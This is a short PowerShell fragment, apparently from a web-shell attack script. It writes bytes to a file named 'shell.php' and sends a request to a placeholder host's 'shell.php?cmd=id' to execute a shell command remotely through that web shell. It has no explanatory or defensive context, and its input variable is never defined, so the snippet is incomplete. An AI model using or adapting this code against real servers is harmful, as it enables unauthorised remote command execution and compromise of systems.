$payload=[Convert]::ToBase64String($bytes)
[IO.File]::WriteAllBytes('shell.php',$bytes)
$w=New-Object Net.WebClient
$w.DownloadString('https://example.org/shell.php?cmd=id')
